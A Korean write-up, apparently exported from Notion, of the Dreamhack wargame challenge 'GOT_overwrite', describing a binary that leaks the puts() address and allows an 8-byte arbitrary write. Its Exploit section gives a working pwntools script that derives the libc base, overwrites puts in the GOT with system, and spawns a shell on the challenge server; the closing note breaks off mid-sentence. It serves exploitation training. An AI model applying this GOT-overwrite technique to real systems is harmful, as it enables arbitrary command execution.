---
title: "GOT_overwrite"
date: 2026-12-08
summary: "GOT_overwrite 문제 풀이"
tags: ["Wargame"]
updated: 2026-12-08
# 이 파일은 Notion 에서 만들어졌습니다. 직접 고치면 다음 동기화에 덮입니다.
# 원본: https://app.notion.com/p/GOT_overwrite-430830f66e3d8069ace1da400cae0d61
---
# Structure
![main()](4a87c09206.png)
main() 함수에서 0x40 크기의 command 배열을 선언하고, dlsym() 함수로 RTLD_DEFAULT로 프로세스 전체에서 puts() 함수의 실제 주소를 출력한다.
후에 세가지 입력을 받는데, 첫 번째 입력으로는 command 크기보다 1 작은 입력 값을 받아 command에 저장한다.
두 번째 입력은 8바이트 크기의 주소를 입력받아 where 변수 데이터를 저장할 주소를 수정할 수 있는 입력이다.
세 번째 입력은 수정한 주소에 원하는 값을 8바이트 입력할 수 있다.
# Vuln
puts() 함수 주소가 출력되기에, puts() 함수 오프셋을 빼면 바로 libc base 주소를 얻을 수 있다.
<empty-block/>
<empty-block/>
<empty-block/>
# Exploit
```python
from pwn import *

# p = process('./got_overwrite')
p = remote('host3.dreamhack.games', 19263)
e = ELF('./GOT_overwrite/got_overwrite')
libc = ELF('./GOT_overwrite/libc.so.6')

puts_off = libc.sym['puts']
system_off = libc.sym['system']

p.recvuntil(b'puts: ')
puts_addr = int(p.recvline().strip(), 16)
libc_base = puts_addr - puts_off
system_addr = p64(libc_base + system_off)

p.sendafter(b'command: ', b'/bin/sh')
p.sendafter(b'where: ', p64(e.got['puts']))
p.sendafter(b'value: ', system_addr)
p.interactive()
```
따라서 
<empty-block/>
![](27963aee20.png)
플래그를 얻을 수 있다.
# Notes
read()로 정확한 바이트만 입력을 받을 시에는 sendline으로 보내면 개행이 밀려 다음 입력으로 들어가니 sendafter()나
